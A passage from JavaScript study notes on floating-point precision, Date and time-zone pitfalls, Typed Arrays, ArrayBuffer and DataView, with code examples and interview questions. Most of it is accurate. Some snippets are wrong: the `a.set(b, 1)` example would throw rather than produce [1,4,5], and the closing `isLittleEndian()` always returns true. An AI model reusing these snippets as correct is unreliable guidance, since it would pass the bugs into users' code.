let total = 0;
for (let i = 0; i < 10; i++) total += 0.1;
total; // 0.9999999999999999 ❌
```

✅ Fix: Use rounding each iteration or integer math.

---

## **17. Division Quirks**

```js
1 / 49 * 49; // 0.9999999999999999
```

Why? Because intermediate rounding occurs before multiplying back.

---

## **18. Precision Limit Example**

```js
0.1234567890123456789; // 0.12345678901234568 (truncated)
```

Only first **15–17 digits** are reliable.

---

## **19. Floating-Point vs BigInt**

| Feature             | Float    | BigInt             |
| ------------------- | -------- | ------------------ |
| Type                | `number` | `bigint`           |
| Fractional support  | ✅        | ❌                  |
| Arbitrary precision | ❌        | ✅ (integer only)   |
| Performance         | Fast     | Slower             |
| Range               | ±10³⁰⁸   | Virtually infinite |
| Safe arithmetic     | ❌        | ✅ (for integers)   |

---

## **20. IEEE-754 Edge Cases**

| Value              | Explanation                                    |
| ------------------ | ---------------------------------------------- |
| `Infinity`         | Overflow (too large)                           |
| `-Infinity`        | Underflow (too small negative)                 |
| `NaN`              | Invalid numeric operation                      |
| `-0`               | Distinct from `0` (`Object.is(-0, 0)` → false) |
| `Number.MIN_VALUE` | Smallest positive (≈ 5e-324)                   |
| `Number.MAX_VALUE` | Largest finite (≈ 1.79e+308)                   |

---

## **21. Practical Fix Patterns**

| Problem                      | Fix                               |
| ---------------------------- | --------------------------------- |
| `0.1 + 0.2` issue            | Round with `.toFixed()`           |
| Cumulative rounding          | Use integer scaling (e.g., cents) |
| Large integer math           | Use `BigInt`                      |
| Repeated decimal ops         | Use decimal library               |
| Comparison                   | Use `Number.EPSILON`              |
| Precision-critical (finance) | Use base-10 math libs             |

---

## **22. Rounding Helpers**

```js
const round = (n, decimals = 2) => 
  Math.round(n * 10 ** decimals) / 10 ** decimals;

round(0.1 + 0.2, 2); // 0.3
```

---

## **23. Quick Real-World Example (Finance)**

❌ Wrong:

```js
let total = 0.1 + 0.2 + 0.3; // 0.6000000000000001
```

✅ Right (scale up):

```js
let total = (10 + 20 + 30) / 100; // 0.6
```

Or with Decimal lib:

```js
Decimal.sum(0.1, 0.2, 0.3).toNumber(); // 0.6
```

---

## **24. Rapid-Fire Interview Questions**

### **Basics**

1. Why does `0.1 + 0.2` not equal `0.3` in JS?
2. What numeric standard does JS use?
3. How many bits does JS use to represent a number?
4. What’s the max safe integer?
5. How many digits of precision can JS reliably represent?

---

### **Intermediate**

6. What is `Number.EPSILON` used for?
7. How to compare two floating-point numbers safely?
8. Why can’t we rely on `.toFixed()` for math?
9. Why are only fractions with denominators of 2ⁿ exact in binary?
10. What happens when you exceed 2⁵³?

---

### **Advanced**

11. Explain how floating-point rounding accumulates in loops.
12. What’s the difference between `Number.MIN_VALUE` and `Number.MIN_SAFE_INTEGER`?
13. How does IEEE-754 represent `NaN`?
14. What’s the binary representation of 0.1?
15. Why is `0.3 / 0.1` not exactly 3?

---

## **25. Summary Table**

| Concept                | Description                        |
| ---------------------- | ---------------------------------- |
| Representation         | IEEE-754 double precision (64-bit) |
| Safe digits            | ~15–17 decimal                     |
| Safe integer           | ±(2⁵³ − 1)                         |
| Main issue             | Binary ≠ decimal fractions         |
| Fix for equality       | Use `Number.EPSILON`               |
| Fix for decimals       | Use scaling or decimal.js          |
| Type safety            | Avoid mixing BigInt and Number     |
| Deterministic rounding | Use `.toFixed()` or integer math   |

---

## **26. Visualization**

```
Decimal: 0.1
Binary : 0.0001100110011001100110011001100110011... (repeats)
Stored : 0.0001100110011001100110011001100110011001100110011001
```

→ **Precision cut** → causes rounding error propagation in math.

---

## **27. One-Line Summary**

> **Floating-point math in JS is not broken — it’s binary.**
> The “weird decimals” come from IEEE-754 rounding;
> mitigate with **scaling, rounding, or decimal libraries**, never compare floats directly.

# **JavaScript: Date & Time Pitfalls (Complete Deep Dive)**

---

## **1. Core Definition**

JavaScript’s `Date` object is a **wrapper around system time**, built on **Unix Epoch time (Jan 1, 1970 UTC)**, representing milliseconds since that epoch.

> Internally:
> A `Date` stores a single **integer timestamp** (in milliseconds) — not time zone, not locale, not DST — just one number.

But because of **time zones**, **DST**, **leap seconds**, and **API quirks**, Date/time in JS is **one of the most error-prone areas**.

---

## **2. The Internal Model**

| Concept      | Value                        |
| ------------ | ---------------------------- |
| Epoch        | Jan 1, 1970, 00:00:00 UTC    |
| Stored Value | Integer (ms since epoch)     |
| Type         | Number                       |
| Precision    | Milliseconds                 |
| Range        | ±8.64e15 ms (~285,616 years) |

Internally, all JS dates are UTC-based — **local conversions happen only when you call local getters/setters or `toString()`**.

---

## **3. Creating Dates (and First Pitfall)**

```js
new Date();             // current local time
new Date(0);            // epoch time (UTC)
new Date('2025-12-02'); // UTC midnight
new Date(2025, 11, 2);  // Local time (December is 11!)
```

### ⚠️ Pitfall: Different Constructors → Different Zones

| Constructor              | Interpreted As | Time Zone       |
| ------------------------ | -------------- | --------------- |
| `new Date('2025-12-02')` | UTC midnight   | UTC             |
| `new Date(2025, 11, 2)`  | Local midnight | Local time zone |

Example:

```js
new Date('2025-12-02').toISOString(); // 2025-12-02T00:00:00.000Z
new Date(2025, 11, 2).toISOString();  // 2025-12-01T18:30:00.000Z (if in +05:30)
```

---

## **4. Month Index Starts at 0**

Yes, `Date` months are **0-based**:
`0 = January`, `11 = December`

```js
new Date(2025, 11, 25); // Dec 25, 2025
new Date(2025, 12, 25); // Jan 25, 2026 ❌ off by one
```

---

## **5. Time Zone Confusion**

Local vs UTC-based methods:

```js
const d = new Date("2025-12-02T00:00:00Z");

d.getHours();      // Local hours (may differ)
d.getUTCHours();   // Always UTC hours
```

### ⚠️ Pitfall:

Two identical ISO strings show **different local times** across regions.

```js
new Date("2025-12-02T00:00:00Z").toString();
// "Tue Dec 02 2025 05:30:00 GMT+0530 (India Standard Time)"
```

---

## **6. DST (Daylight Saving Time) Madness**

DST transitions cause time **jumps or skips**.

Example (US DST ends November 2, 2025):

```js
const d = new Date('2025-11-02T01:30:00');
const oneHourLater = new Date(d.getTime() + 3600000);
console.log(d.toString());            // 01:30 before fallback
console.log(oneHourLater.toString()); // 01:30 again (DST repeat)
```

→ Same local time occurs twice.

And DST start can skip hours entirely:

```js
new Date('2025-03-09T02:30:00');
// Invalid or becomes 03:30:00
```

---

## **7. Implicit Local Parsing**

The **string parser** for `Date()` behaves inconsistently across browsers.

```js
new Date("2025-12-02"); // UTC in modern JS
new Date("2025/12/02"); // Local time (implementation-specific)
```

Always use **ISO 8601 UTC format** (`YYYY-MM-DDTHH:mm:ssZ`) or timestamps.

---

## **8. Time Arithmetic = Floating Nightmare**

Adding time manually via `setHours` or `setDate` can break during DST transitions.

```js
const d = new Date(2025, 2, 9); // DST day
d.setHours(d.getHours() + 24);
```

→ Might result in **23 or 25 hours later**, not exactly 24.

Use milliseconds directly:

```js
new Date(d.getTime() + 24 * 3600 * 1000);
```

---

## **9. JSON Serialization Trap**

`Date.toJSON()` calls `toISOString()` (UTC time), not local.

```js
const d = new Date(2025, 11, 2);
JSON.stringify({ d });
// {"d":"2025-12-01T18:30:00.000Z"} (converted to UTC)
```

→ If server expects local time, you'll send UTC accidentally.

---

## **10. Implicit Number Conversion**

Date converts to number = milliseconds since epoch.

```js
+new Date();  // same as Date.now()
```

But comparing directly is dangerous:

```js
new Date('2025-12-02') > new Date('2025-12-01'); // true
```

Fine — but use `.getTime()` for clarity.

---

## **11. `toISOString()` Always UTC**

```js
new Date('2025-12-02T00:00:00Z').toISOString();
// "2025-12-02T00:00:00.000Z"
new Date(2025, 11, 2).toISOString();
// "2025-12-01T18:30:00.000Z" (local → UTC)
```

→ Looks off by a day if you ignore the time zone difference.

---

## **12. Leap Year Pitfalls**

JavaScript handles leap years correctly — but beware **manual date math**.

```js
new Date(2024, 1, 29); // ✅ Feb 29 (leap)
new Date(2025, 1, 29); // auto-rolls → Mar 1, 2025
```

→ No error, just silently adjusted.

---

## **13. Leap Seconds Ignored**

JS `Date` ignores leap seconds completely — the Unix epoch time model assumes 86400 seconds per day, always.

So, **actual UTC ≠ Date UTC** by seconds over decades, but usually negligible for web apps.

---

## **14. Locale Display Pitfalls**

Formatting depends on system locale, not JS version:

```js
new Date().toLocaleString('en-IN');
// "02/12/2025, 3:15:00 pm"
```

Different systems might output commas, spacing, or scripts differently.

---

## **15. Time Zone Conversion Errors**

If you manually adjust time zones by adding/subtracting hours — you’ll break DST logic.

```js
const utc = new Date();
const local = new Date(utc.getTime() + 5.5 * 3600 * 1000); // ❌ WRONG
```

→ This fails for dates during DST.

✅ Use built-in `Intl.DateTimeFormat` or libraries like `Temporal` (future API).

---

## **16. `Date.parse()` Inconsistencies**

```js
Date.parse("2025-12-02T00:00:00Z"); // UTC
Date.parse("2025/12/02 00:00:00");  // local
```

Always use **ISO format with Z**.

---

## **17. Browser Differences (Legacy)**

Older engines (esp. pre-ES5) parsed non-ISO date strings **differently** by locale.
Modern JS (ES2020+) standardizes ISO parsing — still, **avoid ambiguous formats**.

---

## **18. Timezone Offset Drift**

`.getTimezoneOffset()` can change during the year (DST).

```js
const jan = new Date(2025, 0, 1).getTimezoneOffset();
const jul = new Date(2025, 6, 1).getTimezoneOffset();
jan !== jul; // true (DST difference)
```

→ Never assume constant offset.

---

## **19. Temporal API (Future Fix)**

Upcoming `Temporal` (Stage 3 TC39) fixes most Date flaws.

Example (proposed):

```js
Temporal.ZonedDateTime.from('2025-12-02T00:00[Asia/Kolkata]')
  .add({ days: 1 })
  .toString(); // Accurate day math even across DST
```

✅ No implicit conversions
✅ Accurate time zone data
✅ No DST bugs
✅ Explicit arithmetic

---

## **20. Quick Fix Checklist**

| Problem                | Correct Approach                |
| ---------------------- | ------------------------------- |
| Local vs UTC confusion | Always store UTC, display local |
| DST bugs               | Add milliseconds, not “days”    |
| String parsing         | Always use ISO format           |
| Month indexing         | Remember `0 = Jan`              |
| JSON date offsets      | Parse with timezone awareness   |
| Cross-browser formats  | Avoid slashes `/`, use `-`      |
| Manual timezone math   | Use `Intl` or `Temporal`        |

---

## **21. Rapid-Fire Interview Questions**

### **Basics**

1. What epoch does JS `Date` use?
2. Are JS dates stored as local or UTC?
3. Why is `new Date(2025, 11, 2)` not UTC?
4. Why does `new Date('2025-12-02')` shift on different systems?
5. Is month indexing 0-based or 1-based?

---

### **Intermediate**

6. How does JS handle leap years?
7. Does JS support leap seconds?
8. How does `toISOString()` differ from `toString()`?
9. Why can DST cause skipped hours?
10. How can you reliably add one day?

---

### **Advanced**

11. What’s the difference between `Date.parse()` and `new Date()`?
12. How do you detect DST in JS?
13. Why is JSON serialization in UTC?
14. How does `getTimezoneOffset()` behave in DST?
15. What’s the proposed replacement for `Date`?

---

## **22. Practical Safe Patterns**

✅ **Store as UTC:**

```js
const utcString = new Date().toISOString(); // safe for DBs
```

✅ **Display with locale:**

```js
new Intl.DateTimeFormat('en-IN', {
  dateStyle: 'full',
  timeStyle: 'short'
}).format(new Date());
```

✅ **Add exact days safely:**

```js
const next = new Date(Date.now() + 24 * 60 * 60 * 1000);
```

✅ **Compare by timestamps:**

```js
dateA.getTime() > dateB.getTime();
```

---

## **23. Common Real-World Bugs**

| Bug                        | Example                  | Result                |
| -------------------------- | ------------------------ | --------------------- |
| Parsing “YYYY/MM/DD”       | `new Date('2025/12/02')` | Local (not UTC)       |
| Serializing local date     | JSON shows UTC           | Wrong day in DB       |
| Adding “+1 day”            | DST skips/duplicates     | 23/25 hr shift        |
| Using `setDate()` in loops | Rolls wrong at month end | Off-by-one            |
| Assuming constant offset   | DST change breaks logic  | Incorrect comparisons |

---

## **24. Summary Table**

| Topic          | Default Behavior             | Safer Approach             |
| -------------- | ---------------------------- | -------------------------- |
| Stored format  | UTC timestamp (ms)           | Keep UTC in DB             |
| Constructor    | `new Date(YYYY,MM,DD)` local | Prefer ISO string with `Z` |
| Month indexing | 0–11                         | Always adjust manually     |
| DST            | Affects set/get methods      | Use UTC or Temporal        |
| Parsing        | Browser-dependent            | ISO 8601 only              |
| Leap seconds   | Ignored                      | Unfixable (system-level)   |
| JSON output    | UTC                          | Aware of timezone offset   |

---

## **25. One-Line Summary**

> **JavaScript Date is deceptive:**
> It stores UTC, displays local, ignores leap seconds, breaks on DST, and confuses time zones.
> Always use **UTC internally**, **ISO strings for storage**, and **Intl/Temporal** for user-facing time.

# **JavaScript: Typed Arrays & ArrayBuffer (Full Deep Dive)**

---

## **1. Core Definition**

Typed Arrays and ArrayBuffers are **low-level binary data structures** in JavaScript that allow you to handle **raw bytes**, not just high-level objects.

They’re designed for:

* **Performance-critical code** (like WebGL, audio/video processing, cryptography)
* **Interfacing with binary data** (files, network packets)
* **WebAssembly / native interop**

---

## **2. The Relationship**

| Layer           | Purpose                                                | Example                  |
| --------------- | ------------------------------------------------------ | ------------------------ |
| **ArrayBuffer** | Fixed-size raw binary memory (byte container)          | `new ArrayBuffer(16)`    |
| **TypedArray**  | View that interprets bytes as a specific numeric type  | `new Uint8Array(buffer)` |
| **DataView**    | Low-level flexible accessor (byte offset + endianness) | `new DataView(buffer)`   |

Think of:

> `ArrayBuffer` = Memory
> `TypedArray` = Interpretation (typed view over memory)
> `DataView` = Manual control (for mixed data formats)

---

## **3. ArrayBuffer**

### **Definition**

`ArrayBuffer` is a **generic, fixed-length binary data buffer**.

```js
const buffer = new ArrayBuffer(16);
```

* Holds **16 bytes** of memory (not resizable by default).
* All bytes initialized to `0`.
* Cannot read/write directly — you need a **view** (`TypedArray` or `DataView`).

---

## **4. TypedArray Families**

Each TypedArray maps bytes to a **specific numeric type**.

| TypedArray          | Bytes per Element | Range             | Description            |
| ------------------- | ----------------- | ----------------- | ---------------------- |
| `Int8Array`         | 1                 | -128 → 127        | 8-bit signed           |
| `Uint8Array`        | 1                 | 0 → 255           | 8-bit unsigned         |
| `Uint8ClampedArray` | 1                 | 0 → 255 (clamped) | Used in Canvas         |
| `Int16Array`        | 2                 | -32768 → 32767    | 16-bit signed          |
| `Uint16Array`       | 2                 | 0 → 65535         | 16-bit unsigned        |
| `Int32Array`        | 4                 | -2³¹ → 2³¹-1      | 32-bit signed          |
| `Uint32Array`       | 4                 | 0 → 2³²-1         | 32-bit unsigned        |
| `Float32Array`      | 4                 | IEEE-754 float    | Single precision       |
| `Float64Array`      | 8                 | IEEE-754 float    | Double precision       |
| `BigInt64Array`     | 8                 | ±2⁶³-1            | 64-bit signed BigInt   |
| `BigUint64Array`    | 8                 | 0 → 2⁶⁴-1         | 64-bit unsigned BigInt |

---

## **5. Creating Typed Arrays**

### **A. With Length (new buffer auto-created)**

```js
const arr = new Uint8Array(4);
```

→ creates new `ArrayBuffer` of 4 bytes initialized to zero.

### **B. From Existing ArrayBuffer**

```js
const buffer = new ArrayBuffer(8);
const view = new Uint16Array(buffer);
```

→ 8 bytes = 4 elements (2 bytes each).

### **C. From Array**

```js
const arr = new Float32Array([1.1, 2.2, 3.3]);
```

### **D. From Another TypedArray**

```js
const src = new Uint8Array([10, 20]);
const copy = new Uint8Array(src);
```

---

## **6. Accessing Data**

```js
const arr = new Uint8Array(4);
arr[0] = 255;
arr[1] = 256; // auto wraps (0–255)
console.log(arr); // Uint8Array(4) [255, 0, 0, 0]
```

---

## **7. Shared Underlying Buffer**

Multiple TypedArrays can share the same `ArrayBuffer`.

```js
const buffer = new ArrayBuffer(8);
const view1 = new Uint8Array(buffer);
const view2 = new Uint16Array(buffer);

view1[0] = 255;
console.log(view2[0]); // 255 (same memory)
```

---

## **8. Byte Offset and Length**

You can create views starting from specific byte offsets.

```js
const buffer = new ArrayBuffer(16);
const firstHalf = new Uint8Array(buffer, 0, 8);
const secondHalf = new Uint8Array(buffer, 8, 8);
```

---

## **9. Endianness**

Different CPUs store multi-byte numbers differently:

* **Little-endian:** least significant byte first
* **Big-endian:** most significant byte first

TypedArrays use **native platform endianness**.

For manual control → use `DataView`.

---

## **10. DataView (Fine Control)**

`DataView` allows reading/writing at arbitrary byte offsets and controlling **endianness**.

```js
const buffer = new ArrayBuffer(4);
const view = new DataView(buffer);

view.setUint16(0, 500, true);  // write 16-bit little-endian
console.log(view.getUint16(0, true)); // 500
```

---

## **11. Copying / Slicing**

### **Copy**

```js
const a = new Uint8Array([1, 2, 3]);
const b = new Uint8Array([4, 5, 6]);
a.set(b, 1); // copy b into a starting at index 1
console.log(a); // [1, 4, 5]
```

### **Slice**

```js
const arr = new Uint16Array([10, 20, 30, 40]);
const part = arr.slice(1, 3); // [20, 30]
```

---

## **12. buffer.byteLength & arr.byteLength**

```js
const arr = new Uint16Array(4);
console.log(arr.byteLength); // 8 bytes
console.log(arr.buffer.byteLength); // 8 bytes (same buffer)
```

---

## **13. buffer.byteOffset**

If a view starts in middle of buffer:

```js
const buf = new ArrayBuffer(8);
const arr = new Uint8Array(buf, 2, 4);
console.log(arr.byteOffset); // 2
```

---

## **14. Converting to/from Normal Arrays**

```js
const arr = new Int16Array([10, 20, 30]);
const normal = Array.from(arr); // [10, 20, 30]

const back = new Int16Array(normal);
```

---

## **15. Fill, Map, Reduce (Modern Array methods)**

TypedArrays support all array-like iteration methods.

```js
const arr = new Float32Array([1, 2, 3]);
arr.map(x => x * 2); // Float32Array [2, 4, 6]
arr.filter(x => x > 1); // Float32Array [2, 3]
arr.reduce((a, b) => a + b); // 6
```

---

## **16. Buffer Transfer (Ownership Change)**

In some APIs (e.g., `postMessage` in Workers), ArrayBuffers can be **transferred**, not copied:

* Old buffer becomes detached (zero-length)
* Ownership moves to recipient

```js
const buffer = new ArrayBuffer(16);
worker.postMessage(buffer, [buffer]);
console.log(buffer.byteLength); // 0 (detached)
```

---

## **17. SharedArrayBuffer (Multi-threading)**

Unlike `ArrayBuffer`, `SharedArrayBuffer` allows **shared memory** across threads (Web Workers) with **Atomics** for synchronization.

```js
const sab = new SharedArrayBuffer(4);
const view = new Int32Array(sab);
Atomics.store(view, 0, 123);
```

---

## **18. TypedArray vs Normal Array**

| Feature               | Normal Array        | TypedArray                    |
| --------------------- | ------------------- | ----------------------------- |
| Elements              | Any type            | Fixed numeric type            |
| Length                | Dynamic             | Fixed                         |
| Memory                | Scattered (objects) | Contiguous binary block       |
| Performance           | Slower              | Faster (optimized for binary) |
| Initialization        | `[1, 2, 3]`         | `new Uint8Array([1,2,3])`     |
| Out of range behavior | Expands             | Clamps / wraps                |
| `Array.isArray()`     | true                | false                         |

---

## **19. Real-World Uses**

| Domain                            | Use                        |
| --------------------------------- | -------------------------- |
| **WebGL / WebGPU**                | Vertex buffers, color data |
| **Audio API**                     | PCM sample buffers         |
| **Network APIs (WebRTC, WebUSB)** | Binary packets             |
| **Crypto API**                    | Key material, random bytes |
| **File APIs**                     | Read/write binary files    |
| **Compression / WASM**            | Raw memory exchange        |

---

## **20. Practical Example — Combine Two Typed Arrays**

```js
function concatTyped(a, b) {
  const c = new Uint8Array(a.length + b.length);
  c.set(a);
  c.set(b, a.length);
  return c;
}

concatTyped(new Uint8Array([1,2]), new Uint8Array([3,4]));
// Uint8Array [1, 2, 3, 4]
```

---

## **21. Example — Binary File Read**

```js
const file = await fetch("image.png");
const buffer = await file.arrayBuffer();
const bytes = new Uint8Array(buffer);

console.log(bytes.slice(0, 10)); // first 10 bytes
```

---

## **22. Example — Encoding String to Bytes**

```js
const encoder = new TextEncoder();
const bytes = encoder.encode("Hello");
console.log(bytes); // Uint8Array [72,101,108,108,111]
```

Decoding:

```js
const decoder = new TextDecoder();
decoder.decode(bytes); // "Hello"
```

---

## **23. Example — Multi-Type Data via DataView**

```js
const buffer = new ArrayBuffer(10);
const view = new DataView(buffer);

view.setUint8(0, 255);
view.setInt16(1, -300, true);
view.setFloat32(3, 3.14, true);

console.log(view.getInt16(1, true)); // -300
```

---

## **24. BigInt Typed Arrays**

For 64-bit integers (no rounding):

```js
const bigs = new BigInt64Array([10n, 20n, 30n]);
bigs[1] += 2n;
console.log(bigs); // [10n, 22n, 30n]
```

---

## **25. Rapid Fire Interview Questions**

### **Basics**

1. What is an ArrayBuffer?
2. Can you directly access an ArrayBuffer’s bytes?
3. What are Typed Arrays?
4. Difference between `Uint8Array` and `Float32Array`?
5. Are TypedArrays resizable?

---

### **Intermediate**

6. Can two TypedArrays share one ArrayBuffer?
7. Why use DataView over TypedArray?
8. What is endianness and how do you handle it?
9. What happens when you transfer an ArrayBuffer to a Worker?
10. Difference between `ArrayBuffer` and `SharedArrayBuffer`?

---

### **Advanced**

11. What’s the role of `Atomics` with `SharedArrayBuffer`?
12. Why are TypedArrays faster than regular arrays?
13. How does clamping differ in `Uint8ClampedArray`?
14. How do you convert a string to a binary buffer?
15. Why can’t you resize ArrayBuffers directly?

---

## **26. Summary Table**

| Concept                 | Description               | Example                    |
| ----------------------- | ------------------------- | -------------------------- |
| **ArrayBuffer**         | Raw binary memory         | `new ArrayBuffer(16)`      |
| **TypedArray**          | Typed view over buffer    | `new Uint8Array(buffer)`   |
| **DataView**            | Fine control view         | `new DataView(buffer)`     |
| **SharedArrayBuffer**   | Shared memory for threads | `new SharedArrayBuffer(8)` |
| **TextEncoder/Decoder** | UTF-8 encode/decode       | `encoder.encode("abc")`    |

---

## **27. Visual Diagram**

```
+--------------------------+
|     ArrayBuffer (8B)     |
+--------------------------+
| 00 | 00 | 00 | 00 | 00 | 00 | 00 | 00 |
  ↑           ↑
  │           │
  ├── Uint16Array (view)
  └── Float64Array (view)
```

---

## **28. One-Line Summary**

> **ArrayBuffer** stores bytes.
> **TypedArray** gives typed access.
> **DataView** gives fine-grained control.
> Together, they make JavaScript capable of **true binary-level performance**.

# **JavaScript: DataView (Deep Dive, Zero Gaps)**

---

## **1. Core Concept**

`DataView` is a **low-level interface** that allows you to read and write **binary data** in an `ArrayBuffer`, **byte by byte**, with **explicit control over endianness** (byte order).

> **Purpose:**
> When you need to handle **structured binary data** (e.g., network packets, file formats, image/audio headers) and must control **exact byte layout**.

---

## **2. Relationship Hierarchy**

| Component       | Role                                                                                 |
| --------------- | ------------------------------------------------------------------------------------ |
| **ArrayBuffer** | Raw binary memory (fixed-length bytes)                                               |
| **TypedArray**  | High-level numeric view (single type, fixed endianness)                              |
| **DataView**    | Low-level flexible accessor (multiple data types, byte offsets, explicit endianness) |

Example:

```js
const buffer = new ArrayBuffer(8);
const view = new DataView(buffer);
```

---

## **3. Syntax**

```js
const view = new DataView(buffer [, byteOffset [, byteLength]]);
```

| Parameter    | Meaning                                     |
| ------------ | ------------------------------------------- |
| `buffer`     | The `ArrayBuffer` to view                   |
| `byteOffset` | Starting position in buffer (default: 0)    |
| `byteLength` | Number of bytes to view (default: till end) |

---

## **4. Example Setup**

```js
const buffer = new ArrayBuffer(16);
const view = new DataView(buffer);
```

Memory visualization:

```
+---------------------------------------------------+
| 00 | 00 | 00 | 00 | 00 | 00 | 00 | 00 | 00 | 00 |
+---------------------------------------------------+
           ↑
        DataView
```

---

## **5. Core API — Read & Write Methods**

### **Getter Methods (Read)**

| Method                               | Bytes | Returns                 | Description |
| ------------------------------------ | ----- | ----------------------- | ----------- |
| `getInt8(offset)`                    | 1     | signed int (-128 → 127) |             |
| `getUint8(offset)`                   | 1     | unsigned int (0 → 255)  |             |
| `getInt16(offset, littleEndian)`     | 2     | signed 16-bit           |             |
| `getUint16(offset, littleEndian)`    | 2     | unsigned 16-bit         |             |
| `getInt32(offset, littleEndian)`     | 4     | signed 32-bit           |             |
| `getUint32(offset, littleEndian)`    | 4     | unsigned 32-bit         |             |
| `getFloat32(offset, littleEndian)`   | 4     | IEEE-754 float          |             |
| `getFloat64(offset, littleEndian)`   | 8     | IEEE-754 double         |             |
| `getBigInt64(offset, littleEndian)`  | 8     | BigInt                  |             |
| `getBigUint64(offset, littleEndian)` | 8     | BigInt unsigned         |             |

### **Setter Methods (Write)**

| Method                                      | Bytes | Input  | Description           |
| ------------------------------------------- | ----- | ------ | --------------------- |
| `setInt8(offset, value)`                    | 1     | Number | Write signed 8-bit    |
| `setUint8(offset, value)`                   | 1     | Number | Write unsigned 8-bit  |
| `setInt16(offset, value, littleEndian)`     | 2     | Number | Write signed 16-bit   |
| `setUint16(offset, value, littleEndian)`    | 2     | Number | Write unsigned 16-bit |
| `setInt32(offset, value, littleEndian)`     | 4     | Number | Write signed 32-bit   |
| `setUint32(offset, value, littleEndian)`    | 4     | Number | Write unsigned 32-bit |
| `setFloat32(offset, value, littleEndian)`   | 4     | Number | Write 32-bit float    |
| `setFloat64(offset, value, littleEndian)`   | 8     | Number | Write 64-bit float    |
| `setBigInt64(offset, value, littleEndian)`  | 8     | BigInt | Write 64-bit signed   |
| `setBigUint64(offset, value, littleEndian)` | 8     | BigInt | Write 64-bit unsigned |

---

## **6. Example: Basic Usage**

```js
const buffer = new ArrayBuffer(4);
const view = new DataView(buffer);

view.setUint8(0, 255);       // 0xFF
view.setUint8(1, 127);       // 0x7F
view.setUint16(2, 300, true); // Little-endian write

console.log(view.getUint16(2, true)); // 300
```

---

## **7. Endianness Explained**

### **Endianness = Byte order for multi-byte numbers**

* **Little-endian (LE):** least significant byte first
* **Big-endian (BE):** most significant byte first

```js
const buffer = new ArrayBuffer(2);
const view = new DataView(buffer);

view.setUint16(0, 0x1234, true);
console.log(view.getUint8(0).toString(16)); // "34" (LE)
console.log(view.getUint8(1).toString(16)); // "12"
```

⚙️ On Intel/AMD CPUs → memory is **little-endian**, but DataView lets you **choose explicitly**, so your code works **portably** across systems.

---

## **8. Example: Storing Mixed Data**

```js
const buf = new ArrayBuffer(10);
const view = new DataView(buf);

view.setInt8(0, 42);
view.setFloat32(1, 3.14, true);
view.setUint16(5, 500, false);
```

This buffer now contains a mix of int, float, and ushort values — impossible to achieve with a single TypedArray type.

---

## **9. Example: Reading Binary File Headers**

A 10-byte header format:

```
Byte 0–1: Magic number (Uint16)
Byte 2: Version (Uint8)
Byte 3–6: Timestamp (Uint32)
Byte 7–9: Padding
```

```js
function parseHeader(buffer) {
  const view = new DataView(buffer);
  return {
    magic: view.getUint16(0, false),
    version: view.getUint8(2),
    timestamp: view.getUint32(3, true)
  };
}
```

---

## **10. Using DataView for Cross-Platform Binary Compatibility**

You can **define binary protocols** that behave identically across all architectures (endian-independent).

Example:

```js
view.setUint32(0, 0x01020304, true);  // Write LE
// Always read back in the same endian
const val = view.getUint32(0, true);
```

---

## **11. Comparing DataView vs TypedArray**

| Feature            | **DataView**           | **TypedArray**        |
| ------------------ | ---------------------- | --------------------- |
| Data types         | Multiple mixed         | One fixed type        |
| Endianness         | Controllable           | Native only           |
| Byte offset access | Any                    | Aligned by type size  |
| Use case           | Parsing binary formats | Numerical computation |
| Simplicity         | Verbose                | Simple                |
| Performance        | Slightly slower        | Optimized             |

---

## **12. Example: Manual Structure Encoding**

Simulate a C-struct:

```c
struct Packet {
  uint8  id;
  int16  temp;
  float32  value;
}
```

JS equivalent:

```js
const buf = new ArrayBuffer(7);
const dv = new DataView(buf);

dv.setUint8(0, 1);
dv.setInt16(1, -25, true);
dv.setFloat32(3, 99.5, true);
```

To decode:

```js
const id = dv.getUint8(0);
const temp = dv.getInt16(1, true);
const val = dv.getFloat32(3, true);
```

---

## **13. DataView with BigInt**

For 64-bit values (like file pointers, timestamps):

```js
const buf = new ArrayBuffer(8);
const view = new DataView(buf);

view.setBigUint64(0, 1234567890123456789n, true);
console.log(view.getBigUint64(0, true)); // 1234567890123456789n
```

---

## **14. Read Signed and Unsigned Properly**

```js
const buf = new ArrayBuffer(2);
const dv = new DataView(buf);

dv.setInt16(0, -12345, true);
console.log(dv.getUint16(0, true)); // 53191 (same bits, unsigned)
console.log(dv.getInt16(0, true));  // -12345 (interpreted signed)
```

---

## **15. Extracting and Interpreting Text**

If binary data contains UTF-8 text:

```js
const encoder = new TextEncoder();
const decoder = new TextDecoder();

const buf = encoder.encode("Hi!").buffer;
const dv = new DataView(buf);

console.log(decoder.decode(buf)); // "Hi!"
```

---

## **16. Edge Behavior**

| Case                                   | Behavior            |
| -------------------------------------- | ------------------- |
| Reading beyond buffer                  | Throws `RangeError` |
| Negative offset                        | Throws `RangeError` |
| Writing wrong type (BigInt into Float) | Throws `TypeError`  |
| Reading uninitialized byte             | Returns 0           |
| Detached buffer                        | Throws `TypeError`  |

---

## **17. Performance Notes**

* Slightly **slower** than TypedArrays (more flexibility → less optimization).
* Use when **structure layout** or **endianness control** matters.
* Fast for fixed schema parsing, slower for high-frequency numeric loops.

---

## **18. DataView in Real-World APIs**

| API                    | Purpose                                         |
| ---------------------- | ----------------------------------------------- |
| **FileReader**         | Interpret file chunks (headers, metadata)       |
| **WebSocket / WebRTC** | Decode binary protocols                         |
| **WebGPU / WebGL**     | Create structured buffers for GPU               |
| **Crypto API**         | Handle key material bytes                       |
| **WASM**               | Bridge linear memory for structure manipulation |

---

## **19. Debugging Tip**

Quick byte dump:

```js
const buf = new ArrayBuffer(4);
const dv = new DataView(buf);
dv.setUint32(0, 0x12345678);
console.log([...new Uint8Array(buf)].map(b => b.toString(16).padStart(2, "0")));
// e.g., ["12", "34", "56", "78"] (big-endian)
```

---

## **20. Rapid-Fire Interview Questions**

### **Basics**

1. What is a DataView used for?
2. What’s the difference between DataView and TypedArray?
3. What is an ArrayBuffer?
4. Can DataView handle multiple data types in one buffer?
5. What is endianness?

---

### **Intermediate**

6. What happens if you read beyond buffer bounds?
7. How do you store a 32-bit float little-endian?
8. What’s the difference between `getInt16` and `getUint16`?
9. Can DataView read BigInt values?
10. Why is DataView slower than TypedArray?

---

### **Advanced**

11. How would you parse a binary file header using DataView?
12. How do you detect platform endianness using DataView?
13. What happens if a DataView references a detached buffer?
14. Why is DataView essential for WebAssembly interop?
15. Can DataView and TypedArray share the same ArrayBuffer?

---

## **21. Platform Endianness Detection**

```js
function isLittleEndian() {
  const buffer = new ArrayBuffer(2);
  new DataView(buffer).setUint16(0, 0x00ff, true);
  return new Uint8Array(buffer)[0] === 0xff;
}
